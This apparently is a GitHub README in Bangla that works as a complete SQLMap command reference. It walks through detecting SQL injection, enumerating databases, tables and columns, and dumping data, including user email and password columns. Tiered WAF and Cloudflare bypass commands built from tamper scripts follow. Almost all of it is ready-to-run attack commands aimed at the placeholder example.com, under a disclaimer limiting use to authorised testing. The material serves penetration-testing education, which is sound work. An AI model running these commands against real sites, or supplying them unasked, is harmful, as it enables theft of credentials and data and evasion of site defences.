<div align="center">

# 🎯 SQLMap Ultra Command
### SQL Injection Testing — Complete Command Reference (Bangla)

![SQLMap](https://img.shields.io/badge/Tool-SQLMap-red?style=for-the-badge)
![Language](https://img.shields.io/badge/Language-Bangla%20%7C%20English-green?style=for-the-badge)
![Purpose](https://img.shields.io/badge/Purpose-Educational%20%7C%20Authorized%20Testing-blue?style=for-the-badge)
![License](https://img.shields.io/badge/License-Educational%20Use-orange?style=for-the-badge)

**A to Z SQLMap কমান্ড গাইড — Detection থেকে Dump পর্যন্ত, WAF Bypass সহ সবকিছু এক জায়গায়।**

📄 **Full Guide:** [`SQLMap_Ultra_Command_Guide.txt`](SQLMap_Ultra_Command_Guide.txt)

</div>

---

## ⚠️ সতর্কতা — আগে পড়ো

> এই রিপোজিটরি শুধুমাত্র **শিক্ষামূলক** এবং **অনুমোদিত সিকিউরিটি টেস্টিং**-এর জন্য।
> শুধু **নিজের ল্যাব, নিজের ওয়েবসাইট, বা লিখিত অনুমতি নেওয়া সিস্টেমে** এই কমান্ডগুলো ব্যবহার করবে।
> অন্য কারো সিস্টেমে অনুমতি ছাড়া পরীক্ষা করা **অবৈধ**।
>
> এই গাইডের সব উদাহরণে `example.com` / `your_database` ব্যবহার করা হয়েছে — আসল কোনো সাইটের নাম, ডাটাবেস বা টেবিলের নাম এখানে নেই। নিজের টার্গেটের তথ্য দিয়ে বদলে নাও।

---

## 📑 সূচিপত্র

- [🚀 Quick Start — ৪ ধাপে শুরু](#-quick-start--৪-ধাপে-শুরু)
- [🔍 ধাপ ১ — Injection আছে কিনা চেক](#-ধাপ-১--injection-আছে-কিনা-চেক)
- [📋 ধাপ ২ — Database, Table, Column বের করা](#-ধাপ-২--database-table-column-বের-করা)
- [💾 ধাপ ৩ — ডেটা Dump করা](#-ধাপ-৩--ডেটা-dump-করা)
- [⚡ Ultimate Master Commands — ৪টি পরিস্থিতি](#-ultimate-master-commands--৪টি-পরিস্থিতি)
- [🛡️ WAF Bypass — Level 1 থেকে 5](#️-waf-bypass--level-1-থেকে-5)
- [🧪 Technique নির্বাচন](#-technique-নির্বাচন)
- [🔧 Tamper Scripts](#-tamper-scripts)
- [📊 Risk ও Level](#-risk-ও-level)
- [🐞 সমস্যা হলে কী করবে](#-সমস্যা-হলে-কী-করবে)
- [✅ Final Checklist](#-final-checklist)
- [📁 ফাইল তালিকা](#-ফাইল-তালিকা)

---

## 🚀 Quick Start — ৪ ধাপে শুরু

```bash
# ১. Injection আছে কিনা চেক করো
sqlmap -u "https://example.com/login?user=1" --batch --random-agent

# ২. ডাটাবেসের নাম বের করো
sqlmap -u "https://example.com/login?user=1" --dbs --batch --random-agent

# ৩. টেবিলের নাম বের করো
sqlmap -u "https://example.com/login?user=1" -D your_database --tables --batch --random-agent

# ৪. কলাম বের করে ডেটা Dump করো
sqlmap -u "https://example.com/login?user=1" -D your_database -T users --columns --batch --random-agent
sqlmap -u "https://example.com/login?user=1" -D your_database -T users -C email,password --dump --batch --random-agent
```

> 💡 **মনে রাখবে:** `--batch` মানে প্রশ্ন না করে নিজে থেকে চলবে, `--random-agent` মানে প্রতিবার আলাদা User-Agent ব্যবহার করবে।

---

## 🔍 ধাপ ১ — Injection আছে কিনা চেক

| কাজ | কমান্ড |
|---|---|
| সাধারণ চেক | `sqlmap -u "https://example.com/login?user=1" --batch --random-agent` |
| WAF আছে কিনা দেখা | `sqlmap -u "https://example.com/login?user=1" --identify-waf --batch` |
| শুধু Boolean টেস্ট | `sqlmap -u "https://example.com/login?user=1" --technique=B --batch` |
| শুধু Time-Based টেস্ট | `sqlmap -u "https://example.com/login?user=1" --technique=T --batch` |

### URL না থাকলে — Request ফাইল দিয়ে (`-r`)

যদি POST ফর্ম, লগইন বা কুকি লাগে, Burp Suite থেকে Request কপি করে `request.txt` ফাইলে রাখো, তারপর:

```bash
sqlmap -r request.txt --batch --random-agent
sqlmap -r request.txt --dbs --batch
sqlmap -r request.txt -D your_database --tables --batch
```

---

## 📋 ধাপ ২ — Database, Table, Column বের করা

```bash
# সব ডাটাবেসের নাম
sqlmap -u "https://example.com/login?user=1" --dbs --batch --random-agent

# নির্দিষ্ট ডাটাবেসের সব টেবিল
sqlmap -u "https://example.com/login?user=1" -D your_database --tables --batch --random-agent

# নির্দিষ্ট টেবিলের সব কলাম
sqlmap -u "https://example.com/login?user=1" -D your_database -T users --columns --batch --random-agent

# সব টেবিল + কলাম একসাথে (শর্টকাট)
sqlmap -u "https://example.com/login?user=1" --schema --batch
```

---

## 💾 ধাপ ৩ — ডেটা Dump করা

```bash
# নির্দিষ্ট কলাম Dump (সবচেয়ে নিরাপদ ও দ্রুত)
sqlmap -u "https://example.com/login?user=1" -D your_database -T users -C email,password --dump --batch --random-agent

# পুরো টেবিল Dump
sqlmap -u "https://example.com/login?user=1" -D your_database -T users --dump --batch --random-agent

# পুরো ডাটাবেস Dump (অনেক সময় লাগে — শেষ উপায়)
sqlmap -u "https://example.com/login?user=1" -D your_database --dump --batch --random-agent

# সব ডাটাবেস Dump
sqlmap -u "https://example.com/login?user=1" --dump-all --batch --random-agent
```

| ফ্ল্যাগ | কাজ |
|---|---|
| `--dump` | ডেটা বের করা |
| `--dump-all` | সব ডাটাবেসের সব টেবিল Dump |
| `--fresh-queries` | আগের ক্যাশে না, নতুন করে Query করা |
| `--flush-session` | আগের সেশন মুছে নতুন করে শুরু করা |

---

## ⚡ Ultimate Master Commands — ৪টি পরিস্থিতি

### ১️⃣ সাধারণ টার্গেট (WAF নেই / দুর্বল)

```bash
sqlmap -u "https://example.com/login?user=1" --dbs --batch --random-agent --level=3 --risk=2 --threads=5 --tamper=space2comment,between --dbms=mysql --technique=BEUSTQ
```

### ২️⃣ শক্তিশালী WAF আছে (Cloudflare / ModSecurity)

```bash
sqlmap -u "https://example.com/login?user=1" --dbs --batch --random-agent --level=5 --risk=3 --threads=3 --tamper=space2comment,charencode,randomcase,between,equaltolike --dbms=mysql --technique=BT --time-sec=8 --delay=1
```

### ৩️⃣ শুধু Time-Based কাজ করে (Blind Injection)

```bash
sqlmap -u "https://example.com/login?user=1" --dbs --batch --random-agent --level=5 --risk=3 --technique=T --time-sec=10 --threads=1 --tamper=space2comment,between --dbms=mysql
```

### ৪️⃣ লগইন / কুকি লাগবে (Request ফাইল দিয়ে)

```bash
sqlmap -r request.txt --dbs --batch --random-agent --level=5 --risk=3 --threads=5 --tamper=space2comment,between,charencode --technique=BEUSTQ --dbms=mysql
```

---

## 🛡️ WAF Bypass — Level 1 থেকে 5

| Level | নাম | কখন ব্যবহার করবে | কমান্ড |
|---|---|---|---|
| **1** | Nuclear WAF Bypass | WAF ব্লক করছে | `--level=5 --risk=3 --tamper=space2comment,between,charencode,randomcase,equaltolike,unmagicquotes --technique=BEUSTQ --threads=3 --time-sec=5 --random-agent --dbms=mysql` |
| **2** | Hex + No-Cast | WAF ফিল্টার করছে, Level 1 ব্যর্থ | `--tamper=space2comment,between,hex2char,charencode,randomcase,unmagicquotes,equaltolike --technique=BEU --level=5 --risk=3 --threads=3 --time-sec=5 --random-agent --dbms=mysql` |
| **3** | Time-Based Nuclear | কিছুই কাজ করছে না, শুধু Blind | `--technique=T --time-sec=10 --level=5 --risk=3 --threads=1 --tamper=space2comment,between,charencode --dbms=mysql` |
| **4** | Raw Request Manipulation | লগইন/কুকি লাগবে, WAF ব্লক করছে | `-r request.txt --tamper=space2comment,between,charencode,randomcase,unmagicquotes --technique=BEUSTQ --level=5 --risk=3 --threads=3 --time-sec=5 --random-agent --dbms=mysql` + `--cookie="..."` / `--user-agent="..."` |
| **5** | Parallel Aggressive Scan | সবকিছু একসাথে, দ্রুত | `--tamper=space2comment,between,charencode,randomcase,equaltolike,unmagicquotes,hex2char --technique=BEUSTQ --level=5 --risk=3 --threads=10 --time-sec=5 --random-agent --dbms=mysql` |

### ☁️ Cloudflare Bypass

```bash
sqlmap -u "https://example.com/login?user=1" --dbs --batch --random-agent --level=5 --risk=3 --tamper=space2comment,between,charencode,randomcase --technique=BT --time-sec=8 --delay=2 --user-agent="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36" --dbms=mysql
```

### 🎯 One-Shot Ultimate Command (সবচেয়ে শক্তিশালী)

```bash
sqlmap -u "https://example.com/login?user=1" --dbs --batch --random-agent --level=5 --risk=3 --threads=5 --tamper=space2comment,between,charencode,randomcase,equaltolike,unmagicquotes --technique=BEUSTQ --time-sec=5 --dbms=mysql
```

---

## 🧪 Technique নির্বাচন

| কোড | Technique | কখন ব্যবহার করবে |
|---|---|---|
| `B` | Boolean-based blind | পেজের Response বদলায় |
| `E` | Error-based | Error মেসেজ দেখা যায় |
| `U` | Union query-based | সবচেয়ে দ্রুত, ডেটা সরাসরি আসে |
| `S` | Stacked queries | একসাথে একাধিক Query চালানো যায় |
| `T` | Time-based blind | কিছুই দেখা যায় না, শুধু সময় দিয়ে বোঝা যায় |
| `Q` | Inline queries | বিশেষ ক্ষেত্রে |

```bash
# সব Technique একসাথে (ডিফল্ট)
sqlmap -u "https://example.com/login?user=1" --technique=BEUSTQ --batch

# শুধু Union (সবচেয়ে দ্রুত)
sqlmap -u "https://example.com/login?user=1" --technique=U --batch

# শুধু Time-Based (Blind হলে)
sqlmap -u "https://example.com/login?user=1" --technique=T --time-sec=10 --batch
```

---

## 🔧 Tamper Scripts

WAF বাইপাসের জন্য Payload বদলে দেওয়ার স্ক্রিপ্ট।

| Tamper | কাজ |
|---|---|
| `space2comment` | Space-কে Comment (`/**/`) দিয়ে বদলায় |
| `between` | `>` / `<`-এর বদলে `BETWEEN` ব্যবহার করে |
| `charencode` | অক্ষরগুলো URL-Encode করে |
| `randomcase` | `SELECT` → `SeLeCt` (Case বদলায়) |
| `equaltolike` | `=`-এর বদলে `LIKE` ব্যবহার করে |
| `unmagicquotes` | Magic Quotes বাইপাস করে |
| `hex2char` | Hex কোডকে Char ফাংশনে বদলায় |
| `space2dash` | Space-কে Dash + Comment দিয়ে বদলায় |
| `space2plus` | Space-কে `+` দিয়ে বদলায় |
| `apostrophemask` | Apostrophe এনকোড করে |
| `base64encode` | Payload Base64 এনকোড করে |
| `modsecurityversioned` | ModSecurity বাইপাস (Versioned Comment) |
| `modsecurityzeroversioned` | ModSecurity বাইপাস (Zero Versioned) |

```bash
# একাধিক Tamper একসাথে (কমা দিয়ে)
sqlmap -u "https://example.com/login?user=1" --tamper=space2comment,between,charencode,randomcase --batch
```

---

## 📊 Risk ও Level

| Level | মানে | Risk | মানে |
|---|---|---|---|
| 1 | কম টেস্ট (ডিফল্ট) | 1 | নিরাপদ টেস্ট (ডিফল্ট) |
| 2 | Cookie টেস্ট যোগ হয় | 2 | ভারী Query, সার্ভারে চাপ |
| 3 | User-Agent / Referer টেস্ট যোগ হয় | 3 | বিপজ্জনক Query (UPDATE/DELETE টাইপ) |
| 4 | আরও বেশি Payload | — | — |
| 5 | সবকিছু টেস্ট (সবচেয়ে বেশি) | — | — |

```bash
# নিরাপদ শুরু (ডিফল্ট)
sqlmap -u "https://example.com/login?user=1" --level=1 --risk=1 --batch

# Aggressive
sqlmap -u "https://example.com/login?user=1" --level=5 --risk=3 --batch
```

---

## ⚡ Performance — দ্রুত করার ফ্ল্যাগ

| ফ্ল্যাগ | কাজ |
|---|---|
| `--threads=10` | একসাথে 10টি Request (Time-Based-এ 1 রাখো) |
| `--time-sec=5` | Time-Based Delay ৫ সেকেন্ড |
| `--delay=1` | প্রতিটি Request-এর মধ্যে ১ সেকেন্ড বিরতি |
| `--timeout=30` | Response না এলে ৩০ সেকেন্ড পর ছেড়ে দেওয়া |
| `--retries=3` | ব্যর্থ হলে ৩ বার আবার চেষ্টা করা |
| `--random-agent` | প্রতিবার আলাদা User-Agent |
| `--batch` | প্রশ্ন না করে নিজে থেকে চলা |

---

## 🐞 সমস্যা হলে কী করবে

| সমস্যা | কারণ | সমাধান |
|---|---|---|
| কোনো Injection পাওয়া যাচ্ছে না | Parameter ভুল, বা WAF ব্লক করছে | `--level=5 --risk=3` বাড়াও, Tamper যোগ করো |
| `Connection timed out` | সার্ভার ধীর বা IP ব্লক | `--delay=2 --timeout=30 --retries=3` ব্যবহার করো |
| শুধু Time-Based কাজ করে | Blind Injection | `--technique=T --time-sec=10 --threads=1` |
| WAF ব্লক করছে | Cloudflare / ModSecurity | Level 1–5 Bypass কমান্ড ব্যবহার করো, `--delay=1` দাও |
| `You are not connected to the internet` | নেটওয়ার্ক সমস্যা | ইন্টারনেট চেক করো, VPN বন্ধ করে দেখো |
| Dump ধীর | Thread বেশি, বা Time-Based | `--threads=5` কমাও, `--technique=U` চেষ্টা করো |
| সেশন আটকে গেছে | পুরনো ক্যাশে | `--flush-session` দিয়ে নতুন করে শুরু করো |

---

## ✅ Final Checklist

- [ ] Injection আছে কিনা চেক করেছো (`--batch`)
- [ ] WAF আছে কিনা দেখেছো (`--identify-waf`)
- [ ] ডাটাবেসের নাম বের করেছো (`--dbs`)
- [ ] টেবিলের নাম বের করেছো (`--tables`)
- [ ] কলামের নাম বের করেছো (`--columns`)
- [ ] ডেটা Dump করেছো (`--dump`)
- [ ] কাজ না করলে Level/Risk বাড়িয়েছো (`--level=5 --risk=3`)
- [ ] WAF থাকলে Tamper ব্যবহার করেছো
- [ ] শুধু অনুমোদিত সিস্টেমে পরীক্ষা করেছো ✔️

---

## 📁 ফাইল তালিকা

| ফাইল | বিবরণ |
|---|---|
| [`SQLMap_Ultra_Command_Guide.txt`](SQLMap_Ultra_Command_Guide.txt) | সম্পূর্ণ গাইড — সব কমান্ড, সব পরিস্থিতি, বিস্তারিত ব্যাখ্যাসহ (TXT ফরম্যাট) |
| `README.md` | এই ফাইল — GitHub পেজে সুন্দরভাবে সাজানো সংক্ষিপ্ত রেফারেন্স |

---

<div align="center">

**🎓 শেখো | 🧪 অনুমোদিত ল্যাবে পরীক্ষা করো | 🔒 সুরক্ষিত থাকো**

*DARK WORLD | CYBER SECURITY — LEARN | EXPLORE | SECURE*

</div>
